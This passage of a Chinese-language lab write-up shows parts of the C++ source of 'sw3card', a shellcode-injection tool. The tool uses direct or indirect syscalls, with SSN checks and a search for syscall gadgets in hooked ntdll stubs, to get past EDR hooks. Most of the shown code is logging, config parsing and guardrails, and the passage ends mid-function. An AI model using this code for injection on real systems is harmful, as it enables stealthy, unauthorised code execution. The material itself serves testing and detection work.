    if (s == "INFO") return 1;  // INFO 默认级别
    return (s == "WARN") ? 2 : (s == "ERROR") ? 3 : -1;  // WARN/ERROR 依次提高阈值，其余字符串判为非法
}
// json_escape：把 msg/err 文本转义为 JSON 字符串内容（不含外层引号）。输入任意字节串，
// 返回按 RFC 8259 转义后的字符串；引号/反斜杠/C0 控制字符转义，其余字节（含 UTF-8）原样保留，无失败分支。
std::string json_escape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {  // 按无符号字节遍历，避免高位字节被当作负字符
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }  // 双引号与反斜杠前补反斜杠
        else if (c == '\n') out += "\\n";  // 换行转义为 \n
        else if (c == '\r') out += "\\r";  // 回车转义为 \r
        else if (c == '\t') out += "\\t";  // 制表符转义为 \t
        else if (c < 0x20) {  // 其余 C0 控制字符转成 \u00xx；可打印字节与 UTF-8 多字节原样追加
            char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", unsigned(c)); out += b;
        } else out += static_cast<char>(c);
    }
    return out;
}
// D02 第 4 节：固定字段每行必出；可选字段不适用时省略，不写 null。
// emit_log：向 stderr 输出一行 D02 第 4 节 JSON Lines。输入 level/event/rc/msg 与可选 err/bytes/duration_ms，
// 无返回值；级别非法或低于 g_log_level 时直接返回，stderr 写失败不改变流程与退出码。
// 固定字段 ts/level/component=sw3card/event/session_id=""/task_id=""/rc/msg 每行必出，可选字段非负才追加。
void emit_log(const char* level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", int bytes = -1, int64_t duration_ms = -1) {
    if (level_rank(level) < 0 || level_rank(level) < level_rank(g_log_level)) return;  // 级别过滤：非法级别或低于阈值直接丢弃
    FILETIME ft{}; GetSystemTimePreciseAsFileTime(&ft);  // 高精度 FILETIME 作时间源；116444736000000000 为 1601→1970 的 100ns 间隔
    const uint64_t ticks = (uint64_t(ft.dwHighDateTime) << 32) | ft.dwLowDateTime;  // 合并高/低 32 位为 64 位 FILETIME tick
    const uint64_t ms = (ticks - 116444736000000000ULL) / 10000ULL;  // FILETIME→Unix 毫秒
    struct tm utc{}; const time_t sec = static_cast<time_t>(ms / 1000ULL);  // 拆出整秒供 gmtime_s 转 UTC 日历字段
    gmtime_s(&utc, &sec);
    char ts[32];  // 组装 RFC 3339 UTC 毫秒时间戳，年份 +1900、月份 +1，毫秒三位补零
    std::snprintf(ts, sizeof(ts), "%04d-%02d-%02dT%02d:%02d:%02d.%03uZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<unsigned>(ms % 1000ULL));
    std::string line = "{\"ts\":\"" + std::string(ts) + "\",\"level\":\"" + level +  // 按固定字段顺序拼接 JSON 对象头，msg 截断到 256 字符并转义
        "\",\"component\":\"" + kComponent + "\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + json_escape(msg.substr(0, 256)) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + json_escape(err.substr(0, 256)) + "\"";  // 可选 err：非空才追加并截断到 256 字符
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);  // 可选 bytes：非负才追加（如桩读取与写入字节数）
    if (duration_ms >= 0) line += ",\"duration_ms\":" + std::to_string(duration_ms);  // 可选 duration_ms：非负才追加（如原生调用耗时）
    line += "}\n";
    std::fwrite(line.data(), 1, line.size(), stderr);  // 行尾补换行保证一行一条 JSON，并写入 stderr
    std::fflush(stderr);  // 刷新 stderr，重定向时实时落盘
}
// err_code：拼接「短码: 详情」形式的日志 err 字段。输入 D02 短码与原因文本，
// 返回拼接串；不校验短码是否合法，由调用方按各阶段约定传入。
std::string err_code(const char* code, const std::string& detail) {
    return std::string(code) + ": " + detail;
}
```
条件：见卡头前提；本段另需 `stderr` 可写（被重定向时由调用方把日志文件放在仅当前用户可读写的隔离目录，测试后删除）。
检测/噪声：日志为本程序自产记录，不是系统遥测；重定向到文件时文件创建与写入由调用方 shell 触发，只含 PID、路径、模式、字节数与错误码，不写载荷内容与凭据。

### 3. sw3card.cpp：UTF-8/UTF-16 转换与环境变量读取

本段提供 `utf8_to_wide`、`wide_to_utf8`、`get_env_u8` 与 `valid_utf8`：前两者在 UTF-8 与 Win32 宽字符路径之间严格转换，`get_env_u8` 把 ANSI 环境变量经 `CP_ACP` 归一为 UTF-8，`valid_utf8` 逐码点拒绝非法序列。任一校验失败返回 `false` 或空串，调用方按 `E_JSON`（配置）或 `E_ARG`（路径）处理。

```cpp
// sw3card.cpp 第 3/8 段：UTF-8/UTF-16 转换与环境变量读取
// utf8_to_wide：严格校验 UTF-8 并转换为 Win32 宽字符 API 所需的 UTF-16（Windows wchar_t 为 16 位）。
// 输入字节串 s、输出 out 被重写；返回 true 表示全部合法并转换完成，
// 返回 false 表示非法 UTF-8（截断、非法续字节、过长编码或孤立代理），此时 out 可能含前缀，调用方须丢弃。
bool utf8_to_wide(const std::string& s, std::wstring& out) {
    if (s.empty()) { out.clear(); return true; }  // 空串合法，清空输出后返回
    const int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS,  // MB_ERR_INVALID_CHARS 要求严格校验，先以 nullptr 探测所需 UTF-16 字符数
                                      s.data(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return false;  // n<=0 表示存在非法字节序列
    out.assign(static_cast<size_t>(n), L'\0');  // 按探测长度分配输出缓冲并做二次转换
    if (MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(),
                            static_cast<int>(s.size()), &out[0], n) != n) { out.clear(); return false; }  // 二次转换长度不符时清空 out 并报失败
    return true;
}
// wide_to_utf8：把 UTF-16 宽字符串编码回 UTF-8。输入 s、输出 out 被重写；
// 返回 true 表示转换成功，false 表示非法代理项或转换失败并清空 out；用于命令行与环境变量文本。
bool wide_to_utf8(const std::wstring& s, std::string& out) {
    if (s.empty()) { out.clear(); return true; }  // 空串合法
    const int n = WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS,  // WC_ERR_INVALID_CHARS 拒绝孤立代理，先探测 UTF-8 字节数
                                      s.data(), static_cast<int>(s.size()), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return false;  // 探测失败直接返回 false
    out.assign(static_cast<size_t>(n), '\0');  // 分配输出缓冲
    if (WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, s.data(),
                            static_cast<int>(s.size()), &out[0], n, nullptr, nullptr) != n) {  // 二次转换长度不符时清空 out
        out.clear(); return false;
    }
    return true;
}
// get_env_u8：读取环境变量并统一为 UTF-8 文本。输入变量名 name，返回 UTF-8 字符串；
// 未设置、为空或转换失败均返回空串；Windows ANSI 环境变量经 CP_ACP→UTF-16→UTF-8 转换。
std::string get_env_u8(const char* name) {
    std::string u8;
    if (!name || !*name) return u8;  // 空变量名直接返回空串
    const char* v = std::getenv(name);  // getenv 返回 CRT 内部存储，只读使用
    if (!v || !*v) return u8;  // 空环境变量按未设置处理（不覆盖其他配置层）
    // Windows ANSI 环境变量经 CP_ACP 读入，统一转 UTF-8 后校验与转换。
    const std::string a = v;  // 保留 ANSI 字节串副本用于转换
    const int n = MultiByteToWideChar(CP_ACP, 0, a.data(), static_cast<int>(a.size()), nullptr, 0);  // 先以 CP_ACP 探测 UTF-16 长度
    if (n > 0) {  // 长度有效才分配并做二次转换，成功后编码为 UTF-8
        std::wstring w(static_cast<size_t>(n), L'\0');
        if (MultiByteToWideChar(CP_ACP, 0, a.data(), static_cast<int>(a.size()), &w[0], n) == n)
            wide_to_utf8(w, u8);
    }
    return u8;
}
// valid_utf8：逐码点严格校验输入是否为合法 UTF-8。输入字节串 s，返回 true/false；
// 拒绝非法首字节、截断序列、非法续字节、过长编码、>U+10FFFF 与 UTF-16 代理区码点；
// 供 parse_flat_json 在解析配置前拒绝非 UTF-8 文本。
bool valid_utf8(const std::string& s) {
    for (size_t i = 0; i < s.size();) {  // 按码点步进扫描，不逐字节简单检查
        const unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }  // ASCII 单字节直接通过
        size_t need = 0; uint32_t cp = 0;  // need 为续字节数：2 字节 0xC0..、3 字节 0xE0..、4 字节 0xF0..
        if ((c & 0xE0) == 0xC0) { need = 1; cp = c & 0x1Fu; }  // 110xxxxx：2 字节序列，取低 5 位
        else if ((c & 0xF0) == 0xE0) { need = 2; cp = c & 0x0Fu; }  // 1110xxxx：3 字节序列，取低 4 位
        else if ((c & 0xF8) == 0xF0) { need = 3; cp = c & 0x07u; }  // 11110xxx：4 字节序列，取低 3 位
        else return false;  // 孤立续字节或 0xF8 以上首字节非法
        if (i + need >= s.size()) return false;  // 剩余字节不足 need 时为截断序列
        for (size_t k = 1; k <= need; ++k) {  // 逐续字节校验并拼入码点
            const unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;  // 续字节必须形如 10xxxxxx
            cp = (cp << 6) | (d & 0x3Fu);  // 低 6 位并入码点
        }
        if ((need == 1 && cp < 0x80) || (need == 2 && cp < 0x800) ||  // 拒绝过长编码（overlong）、超范围码点与孤立代理项
            (need == 3 && cp < 0x10000) || cp > 0x10FFFF ||
            (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += need + 1;  // 前移一个完整码点的字节数
    }
    return true;
}
```
条件：见卡头前提；本段为纯内存转换与本机环境变量读取，无额外系统前提。
检测/噪声：无独立行为，随主流程（配置合并 load_config）触发；不产生文件、进程或网络事件。

### 4. sw3card.cpp：扁平 JSON 解析与十进制整数校验

本段实现只依赖标准库的扁平对象解析器 `parse_flat_json` 与字符串解码 `parse_json_string`，并给出 `parse_u32_decimal`。只收字符串与十进制整数值，拒绝 BOM、非 UTF-8、重复键、嵌套对象/数组、`\u` 转义、浮点与尾随内容；任何不符返回 `false`，由 `load_config` 归 `E_JSON`（退出 3）。

```cpp
// sw3card.cpp 第 4/8 段：扁平 JSON 解析与十进制整数校验
// parse_json_string：从位置 pos 解析一个 JSON 字符串并解码简单转义。输入文本 t 与引用 pos，
// 输出 out 并前移 pos；返回 true 表示遇到闭合引号，false 表示起始非引号、未转义控制字符、
// 非法转义（含 \u）或文本结束未闭合；据此拒绝含 \u 的配置字符串。
bool parse_json_string(const std::string& t, size_t& pos, std::string& out) {
    if (pos >= t.size() || t[pos++] != '"') return false;  // 起始必须是双引号且位置有效
    out.clear();  // 清空前一次输出
    while (pos < t.size()) {
        const char c = t[pos++];  // 逐字符扫描到闭合引号或文本耗尽
        if (c == '"') return true;  // 未转义双引号结束字符串
        if (static_cast<unsigned char>(c) < 0x20) return false;  // RFC 8259 禁止未转义的 <0x20 控制字符
        if (c != '\\') { out += c; continue; }  // 普通字节（含 UTF-8 多字节）原样写入
        if (pos >= t.size()) return false;  // 反斜杠后必须还有转义字符
        const char e = t[pos++];
        switch (e) {  // 仅支持引号/反斜杠/斜杠与 b/f/n/r/t，\u 与未知转义一律拒绝
            case '"': out += '"'; break; case '\\': out += '\\'; break;
            case '/': out += '/'; break;  case 'b': out += '\b'; break;
            case 'f': out += '\f'; break; case 'n': out += '\n'; break;
            case 'r': out += '\r'; break; case 't': out += '\t'; break;
            default: return false;  // 拒绝 \u 与未知转义
        }
    }
    return false;  // 到文本末尾仍未闭合
}
// 扁平对象：只收字符串/整数值；拒绝 BOM、非 UTF-8、重复键、嵌套、浮点与尾随内容。
// parse_flat_json：解析顶层扁平 JSON 对象到字段表。输入文本 t、输出 kv；返回 true 表示合法，
// false 表示超 1 MiB、BOM、非 UTF-8、顶层非对象、重复键、嵌套对象/数组、浮点、尾随内容或语法错误；
// 只接受字符串与十进制整数值，其他类型留给上层按字段类型校验处理。
bool parse_flat_json(const std::string& t, std::map<std::string, std::string>& kv) {
    if (t.size() > kMaxConfigBytes || t.size() < 2) return false;  // 大小 2..1 MiB 限制，避免超大配置
    if (t[0] == '\xEF' && t[1] == '\xBB' && t[2] == '\xBF') return false;  // 拒绝 UTF-8 BOM（EF BB BF）
    if (!valid_utf8(t)) return false;  // 严格 UTF-8 校验
    auto ws = [&](size_t& p) { while (p < t.size() && std::isspace(static_cast<unsigned char>(t[p]))) ++p; };  // ws lambda：跳过 JSON 允许的空白字符
    size_t p = 0; ws(p);  // 跳过对象前空白
    if (t[p++] != '{') return false;  // 顶层必须是对象
    ws(p);
    if (p < t.size() && t[p] == '}') { ws(++p); return p == t.size(); }  // 空对象 {} 合法，允许尾部空白
    while (true) {  // 逐个解析 key: value 对
        std::string key, val;
        if (!parse_json_string(t, p, key)) return false;  // 键必须是 JSON 字符串
        ws(p); if (t[p++] != ':') return false;  // 键后必须是冒号
        ws(p); if (p >= t.size()) return false;  // 冒号后必须有值
        if (t[p] == '"') {  // 字符串值：解码简单转义
            if (!parse_json_string(t, p, val)) return false;
        } else if (t[p] == '-' || std::isdigit(static_cast<unsigned char>(t[p]))) {  // 整数词法：可选负号加至少一位数字，拒绝浮点/布尔/null/对象/数组
            const size_t start = p;  // 记录整数起始位置供 substr 提取
            if (t[p] == '-') ++p;  // 负号后必须有数字
            if (p >= t.size() || !std::isdigit(static_cast<unsigned char>(t[p]))) return false;  // 跳过整数数字
            while (p < t.size() && std::isdigit(static_cast<unsigned char>(t[p]))) ++p;
            val = t.substr(start, p - start);  // 保存原始整数文本，由上层 parse_u32_decimal 判范围
        } else return false;
        if (!kv.emplace(key, val).second) return false;  // 重复键
        ws(p);  // 值后跳过空白并检查分隔符
        if (p >= t.size()) return false;
        if (t[p] == ',') { ++p; ws(p); continue; }  // 逗号后继续下一字段
        if (t[p] == '}') { ++p; break; }  // 右花括号结束对象
        return false;
    }
    ws(p); return p == t.size();  // 对象结束后只允许空白，否则视为尾随内容
}
// parse_u32_decimal：把纯十进制字符串解析为 uint32_t。输入 s、输出 out；
// 返回 true 表示合法且未溢出，false 表示空串、超过 10 位、含非数字或大于 0xFFFFFFFF；
// 供 target_pid 与 wait_ms 按来源分别归类 E_ARG（命令行）或 E_VERIFY（环境/JSON）。
bool parse_u32_decimal(const std::string& s, uint32_t& out) {
    if (s.empty() || s.size() > 10) return false;  // 长度上限 10 位（0xFFFFFFFF 共 10 位十进制）
    uint64_t v = 0;  // 用 64 位累加检测 32 位溢出
    for (char c : s) {
        if (!std::isdigit(static_cast<unsigned char>(c))) return false;  // 逐位校验纯十进制数字
        v = v * 10 + static_cast<uint32_t>(c - '0');  // 十进制累加
        if (v > 0xFFFFFFFFULL) return false;  // 超过 uint32_t 上界即拒绝
    }
    out = static_cast<uint32_t>(v); return true;  // 写入结果
}
```
条件：见卡头前提；本段另需输入文本已由 `load_config` 限制在 1 MiB 内并校验为 UTF-8 无 BOM。
检测/噪声：无独立行为，随主流程（配置合并 load_config）触发；内存解析不产生系统遥测。

### 5. sw3card.cpp：配置结构、用法与四层配置合并

本段定义 `Config` 与 `kUsage`，并在 `load_config` 中解析本卡自有选项后按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」合并各占位符与 `wait_ms`。合法时更新 `g_log_level` 并写 `config.loaded`；`--help` 返回 -1，未知参数、缺值、路径超长、PID/超时越界或非法级别返回 1（`E_ARG`），显式配置缺失返回 1、JSON 解析失败返回 3（`E_JSON`）、字段类型或数值错误按来源返回 1/3。

```cpp
// sw3card.cpp 第 5/8 段：配置结构、用法与四层配置合并
// Config：四层配置合并后的运行选项。pid/wait_ms 默认取编译期宏，shellcode 为 UTF-16 路径，
// log_level 默认为 INFO、mode 仅命令行提供（默认 direct），selftest 为离线自检开关。
struct Config {
    uint32_t pid = CSKF_TARGET_PID_DEFAULT, wait_ms = CSKF_WAIT_MS_DEFAULT;
    std::wstring shellcode;
    std::string log_level = CSKF_LOG_LEVEL_DEFAULT, mode = "direct";
    bool selftest = false;
};
// kUsage：--help 打印的用法文本，列出本卡自有选项与配置优先级说明。
const char* kUsage =
    "sw3card [--config <file>] [--pid <uint32>] [--shellcode <file>] "
    "[--log-level DEBUG|INFO|WARN|ERROR] [--mode direct|indirect] "
    "[--wait-ms 100..600000] [--selftest] [--help]\n";
// 返回 0=配置可用，-1=已处理 --help，其余=D02 退出码。
// load_config：解析命令行并按「命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏」合并配置。
// 输入 argc/argv、输出 cfg；返回 0 表示配置可用，-1 表示已处理 --help，
// 1 表示命令行/路径/护栏错误（E_ARG），3 表示 JSON 解析或字段类型错误（E_JSON/E_VERIFY）；
// 合法时更新全局 g_log_level 并写 config.loaded，本函数不打开目标进程。
int load_config(int argc, wchar_t** argv, Config& cfg) {
    std::wstring cli_cfg, cli_pid, cli_stub, cli_level, cli_mode, cli_wait;  // 分层暂存命令行文本，避免先用默认值覆盖
    bool cfg_explicit = false;  // 显式配置路径标记：决定默认文件缺失时是否报错
    for (int i = 1; i < argc; ++i) {  // 从第一个参数开始扫描
        const std::wstring a = argv[i];
        if (a == L"--help") return -1;  // --help 立即返回 -1，由 run 打印用法退出 0
        if (a == L"--selftest") { cfg.selftest = true; continue; }  // --selftest 置位后继续解析其余参数
        std::wstring* dst = nullptr;  // dst 指向本次选项对应的命令行暂存变量
        if (a == L"--config") { dst = &cli_cfg; cfg_explicit = true; }  // --config 指定 JSON 入口路径，标记显式
        else if (a == L"--pid") dst = &cli_pid;  // --pid 指定自建测试进程 PID
        else if (a == L"--shellcode") dst = &cli_stub;  // --shellcode 指定自备无害桩路径
        else if (a == L"--log-level") dst = &cli_level;  // --log-level 覆盖日志级别
        else if (a == L"--mode") dst = &cli_mode;  // --mode 选择 direct 或 indirect
        else if (a == L"--wait-ms") dst = &cli_wait;  // --wait-ms 覆盖远线程等待超时
        else {
            emit_log("ERROR", "fatal", 1, "unknown option", err_code("E_ARG", a.size() ? "bad argument" : "empty"));  // 未知参数记 fatal(E_ARG) 并返回 1
            return 1;
        }
        if (i + 1 >= argc) {  // 所有带值选项都要求存在下一个参数，缺值记 fatal(E_ARG)
            emit_log("ERROR", "fatal", 1, "missing option value", err_code("E_ARG", "missing value"));
            return 1;
        }
        *dst = argv[++i];  // 消费选项值并前移下标
    }
    emit_log("DEBUG", "config.load", 0, "merging cli > env > json > compile defaults");  // 合并前记录 DEBUG 级入口事件
    // 入口路径：--config > CSKF_CONFIG > 编译默认；默认文件不存在时跳过文件层。
    std::wstring path = cli_cfg;  // 入口路径优先级：--config > CSKF_CONFIG > 编译默认
    if (path.empty()) path = _wgetenv(L"CSKF_CONFIG") ? std::wstring(_wgetenv(L"CSKF_CONFIG")) : std::wstring();  // 环境变量非空才作为显式配置路径；_wgetenv 返回宽字符串
    if (path.empty()) {  // 未指定时回退编译默认路径
        std::string def;  // 默认宏为 UTF-8，转成宽字符供 ifstream 打开
        if (!utf8_to_wide(CSKF_CONFIG_DEFAULT, def)) return 1;
        path = def;
    } else cfg_explicit = true;  // 来自环境变量即视为显式路径
    if (path.size() > kMaxPathChars) {  // 路径超过 260 字符按 E_ARG 拒绝
        emit_log("ERROR", "fatal", 1, "config path too long", err_code("E_ARG", "path > 260"));
        return 1;
    }
    std::map<std::string, std::string> json_kv;  // JSON 字段表（键→字符串值）
    {
        std::ifstream f(path.c_str(), std::ios::binary);  // 二进制模式读取配置，避免换行转换影响 UTF-8 校验
        if (f) {  // 文件存在才解析，默认路径缺失跳过文件层
            const std::string raw((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());  // 一次读入全部字节
            if (!parse_flat_json(raw, json_kv)) {  // 扁平 JSON 解析失败归 E_JSON(3)
                emit_log("ERROR", "fatal", 3, "invalid json config", err_code("E_JSON", "parse failed"));
                return 3;
            }
            for (const auto& kv : json_kv) {  // 未知字段只记一次计数 WARN，不打印字段名与值
                if (kv.first != "target_pid" && kv.first != "shellcode_file" &&  // 只识别 target_pid/shellcode_file/log_level/wait_ms
                    kv.first != "log_level" && kv.first != "wait_ms") {
                    if (g_unknown_warned++ == 0)  // g_unknown_warned 保证告警只输出一次
                        emit_log("WARN", "config.unknown", 0, "unknown fields ignored: count>=1");
                }
            }
        } else if (cfg_explicit) {  // 显式配置路径打不开按 E_ARG(1) 拒绝
            emit_log("ERROR", "fatal", 1, "explicit config unreadable", err_code("E_ARG", "config missing"));
            return 1;
        }
    }
    auto merge_str = [&](const std::wstring& cli, const char* env, const char* key, const char* def) {  // merge_str：按命令行 > 环境变量 > JSON > 默认值合并字符串字段，返回 UTF-8 文本
        std::string u8;
        if (!cli.empty() && wide_to_utf8(cli, u8)) return u8;  // 命令行非空且能转 UTF-8 时优先级最高
        u8 = get_env_u8(env);  // 环境变量非空次之
        if (!u8.empty()) return u8;
        auto it = json_kv.find(key);  // JSON 字段存在则取其值，否则用编译默认
        return (it != json_kv.end()) ? it->second : std::string(def);
    };
    auto merge_u32 = [&](const std::wstring& cli, const char* env, const char* key,  // merge_u32：合并数值字段并写回 dst，src 记录来源（1=CLI/2=env/3=JSON）以区分错误码
                         uint32_t def, uint32_t& dst, const char* field) -> int {
        std::string raw; int src = 0;
        if (!cli.empty() && wide_to_utf8(cli, raw)) src = 1;  // 依次尝试命令行与环境变量
        else if (!(raw = get_env_u8(env)).empty()) src = 2;  // 环境变量非空作为第二来源
        else {  // 再查 JSON 字段，缺失则采用默认值
            auto it = json_kv.find(key);
            if (it == json_kv.end()) { dst = def; return 0; }  // 未显式提供数值时直接采用默认
            raw = it->second; src = 3;  // 记录 JSON 来源与原始文本
        }
        uint32_t v = 0;
        if (!parse_u32_decimal(raw, v)) {  // 非法十进制按来源分流：命令行 E_ARG(1)，环境/JSON E_VERIFY(3)
            const char* code = (src == 1) ? "E_ARG" : "E_VERIFY";
            emit_log("ERROR", "fatal", (src == 1) ? 1 : 3,  // 写 fatal 日志，错误短码与退出码一一对应
                     std::string("invalid numeric value for ") + field, err_code(code, field));
            return (src == 1) ? 1 : 3;
        }
        dst = v; return 0;  // 写入解析结果
    };
    int rc = merge_u32(cli_pid, "CSKF_TARGET_PID", "target_pid", CSKF_TARGET_PID_DEFAULT, cfg.pid, "target_pid");  // 合并目标 PID（0/4/当前进程将在护栏处拒绝）
    if (rc) return rc;  // 数值合并失败原样返回退出码
    rc = merge_u32(cli_wait, "CSKF_WAIT_MS", "wait_ms", CSKF_WAIT_MS_DEFAULT, cfg.wait_ms, "wait_ms");  // 合并远线程等待超时（护栏要求 100..600000）
    if (rc) return rc;
    const std::string stub_u8 = merge_str(cli_stub, "CSKF_SHELLCODE_FILE",  // 合并自备桩路径
                                          "shellcode_file", CSKF_SHELLCODE_FILE_DEFAULT);
    if (stub_u8.empty() || stub_u8.size() > kMaxPathChars || !utf8_to_wide(stub_u8, cfg.shellcode)) {  // 路径非空、≤260 字符且为合法 UTF-8，否则 E_ARG(1)
        emit_log("ERROR", "fatal", 1, "invalid shellcode path", err_code("E_ARG", "path > 260 or invalid utf8"));
        return 1;
    }
    cfg.log_level = merge_str(cli_level, "CSKF_LOG_LEVEL", "log_level", CSKF_LOG_LEVEL_DEFAULT);  // 合并日志级别与模式；mode 仅命令行提供，默认 direct
    cfg.mode = merge_str(cli_mode, "", "", "direct");  // 空环境变量名与空 JSON 键使 mode 只取命令行或默认
    g_log_level = cfg.log_level;  // 更新全局日志阈值，后续事件按此过滤
    if (level_rank(cfg.log_level) < 0 || (cfg.mode != "direct" && cfg.mode != "indirect") ||  // 护栏：级别/模式/PID/超时四项一次性校验，不通过则 E_ARG(1)
        cfg.pid == 0 || cfg.pid == 4 || cfg.pid == GetCurrentProcessId() ||  // PID 0、4 与当前进程被拒绝，避免误伤系统或自身
        cfg.wait_ms < 100 || cfg.wait_ms > 600000) {  // wait_ms 限制在 100..600000，避免 INFINITE 或过短等待
        emit_log("ERROR", "fatal", 1, "parameter or guardrail check failed", err_code("E_ARG", "config"));
        return 1;
    }
    emit_log("INFO", "config.loaded", 0,  // 记录合并摘要（PID/模式/超时/日志级别），不含配置原文与桩内容
             "config loaded: pid=" + std::to_string(cfg.pid) + " mode=" + cfg.mode +
             " wait_ms=" + std::to_string(cfg.wait_ms) + " log_level=" + cfg.log_level);
    return 0;  // 配置可用
}
```
条件：见卡头前提；本段另需按 D02 优先级提供命令行/`CSKF_*` 环境变量/JSON 配置；显式 `--config` 或 `CSKF_CONFIG` 指向的文件必须存在且可读，目标 PID 不得为 0、4 或当前进程。
检测/噪声：读取配置与环境变量属于本机操作，不产生目标侧改动；未知字段只记一次 `config.unknown` 计数 WARN，`config.loaded` 不含配置原文与桩内容。

### 6. sw3card.cpp：桩文件读取、SSN 校验与 ntdll gate 解析

本段实现 `read_payload`（1 B–16 MiB 无害桩读取）、`hex_head`（日志前 8 字节摘要）、`validate_ssns`（哨兵/0/上界/重复校验）与 `GateInfo`/`resolve_gate`（只读解析目标 `ntdll!Nt*` 桩内 `0F 05 C3`）。后者校验 System32 路径与 `MEM_IMAGE` 页属性，记录入口干净/挂钩态；任一失败返回 `false`，由调用方归 `E_NOT_FOUND`(1) 或 `E_VERIFY`(3)。

```cpp
// sw3card.cpp 第 6/8 段：桩文件读取、SSN 校验与 ntdll gate 解析
// read_payload：把自备无害测试桩文件全部读入字节向量。输入 UTF-16 路径，输出 out；
// 返回 true 表示读取完整且长度在 1 B–16 MiB；false 表示打不开、空文件、超长或短读，
// 调用方在 --selftest 归 E_NOT_FOUND(1)、正式运行归 E_VERIFY(3)。
bool read_payload(const std::wstring& path, std::vector<BYTE>& out) {
    std::ifstream f(path.c_str(), std::ios::binary);  // 二进制只读打开
    if (!f) return false;  // 打不开直接返回 false
    std::vector<BYTE> v((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());  // 一次性读入全部字节；内存不足异常由上层兜底
    if (v.empty() || v.size() > kMaxPayloadBytes) return false;  // 空桩或超过 16 MiB 直接拒绝
    out.swap(v); return true;  // 校验通过才交换到输出向量
}
// hex_head：取字节向量前 8 字节格式化为大写十六进制文本。输入 v，返回字符串；
// 仅用于 payload.loaded 日志摘要，不打印完整载荷，无失败分支。
std::string hex_head(const std::vector<BYTE>& v) {
    std::string s; char b[4];
    for (size_t i = 0; i < std::min<size_t>(8, v.size()); ++i) {  // 最多取 8 字节，每字节按两位十六进制输出
        std::snprintf(b, sizeof(b), "%02X", unsigned(v[i])); s += b;
    }
    return s;
}
// validate_ssns：校验 MASM 导出的三个编译期 SSN。输入三个常量（由 sw3stubs.asm 导出），
// 输出 ssn.reject 日志；返回 true 表示三个值均在 1..0xFFF 且互不相同，
// 否则返回 false，由调用方退出 3（E_VERIFY），不读桩也不打开进程。
bool validate_ssns() {
    const DWORD v[3] = { SW3_SsnNtAllocateVirtualMemory,  // 按 NtAllocateVirtualMemory/NtWriteVirtualMemory/NtCreateThreadEx 顺序收集
                         SW3_SsnNtWriteVirtualMemory, SW3_SsnNtCreateThreadEx };
    for (DWORD x : v) {  // 拒绝 0xFFFFFFFF 哨兵、0 与超过 x64 服务号上界的值
        if (x == kInvalidSsn || x == 0 || x >= kSsnUpperBound) {
            emit_log("ERROR", "ssn.reject", 3,  // ssn.reject 提示构建时按目标 build 注入 /DSSN_*=<SSN>
                     "SSN not injected or out of range; supply /DSSN_*=<SSN> per target build",
                     err_code("E_VERIFY", "SSN sentinel or range"));
            return false;
        }
    }
    if (v[0] == v[1] || v[0] == v[2] || v[1] == v[2]) {  // 三个不同服务不可能同号
        emit_log("ERROR", "ssn.reject", 3, "duplicate SSN values", err_code("E_VERIFY", "SSN collision"));
        return false;
    }
    return true;  // 三个 SSN 校验通过
}
// GateInfo：只读解析 ntdll!Nt* 目标桩得到的元数据。api_rva 为导出相对 ntdll 基址的 RVA，
// syscall_offset 为 0F 05 C3 在桩内的偏移；clean 标记入口 4C 8B D1 B8 干净态，
// hooked 标记入口 E9 被 inline hook 态，仅用于日志说明，不决定是否执行。
struct GateInfo { uintptr_t api_rva = 0; size_t syscall_offset = 0; bool clean = false, hooked = false; };
// 只读解析 ntdll!Nt* 目标桩自身的 0F 05 C3；校验 System32 路径与 MEM_IMAGE 页属性。
// resolve_gate：只读解析单个 ntdll!Nt* 目标桩内的 syscall;ret 地址。输入 api_name，
// 输出 info；返回 true 表示在目标桩 +0x08..+0x40 内找到 0F 05 C3，
// 否则返回 false（ntdll 非 System32、导出缺失、页非 MEM_IMAGE 或未找到指令序列），由调用方退出 3。
bool resolve_gate(const char* api_name, GateInfo& info) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");  // 取当前进程已加载的 ntdll；不增加引用计数
    if (!ntdll) return false;  // 模块缺失直接拒绝
    wchar_t dll_path[MAX_PATH]{};  // 读取完整模块路径以校验 System32 来源
    const DWORD len = GetModuleFileNameW(ntdll, dll_path, MAX_PATH);  // 长度为 0 或达到 MAX_PATH（可能截断）时拒绝
    if (len == 0 || len >= MAX_PATH) return false;
    std::wstring lower(dll_path, len);  // 转小写做不区分大小写的路径后缀比较
    std::transform(lower.begin(), lower.end(), lower.begin(), [](wchar_t c) {  // 宽字符小写转换 lambda（towlower 依赖当前区域设置）
        return static_cast<wchar_t>(std::towlower(c));
    });
    if (lower.size() < 20 || lower.compare(lower.size() - 20, 20, L"\\system32\\ntdll.dll") != 0)  // 拒绝非 System32 的 ntdll（DLL 搜索顺序劫持防护），仅检查末尾 20 字符路径
        return false;  // 拒绝非 System32 的 ntdll（DLL 搜索顺序劫持防护）
    FARPROC api = GetProcAddress(ntdll, api_name);  // 按导出名获取目标桩入口地址
    if (!api) return false;  // 导出不存在直接拒绝
    MEMORY_BASIC_INFORMATION mbi{};  // 查询导出地址所在内存页属性
    if (VirtualQuery(reinterpret_cast<LPCVOID>(api), &mbi, sizeof(mbi)) != sizeof(mbi)) return false;  // VirtualQuery 失败直接拒绝
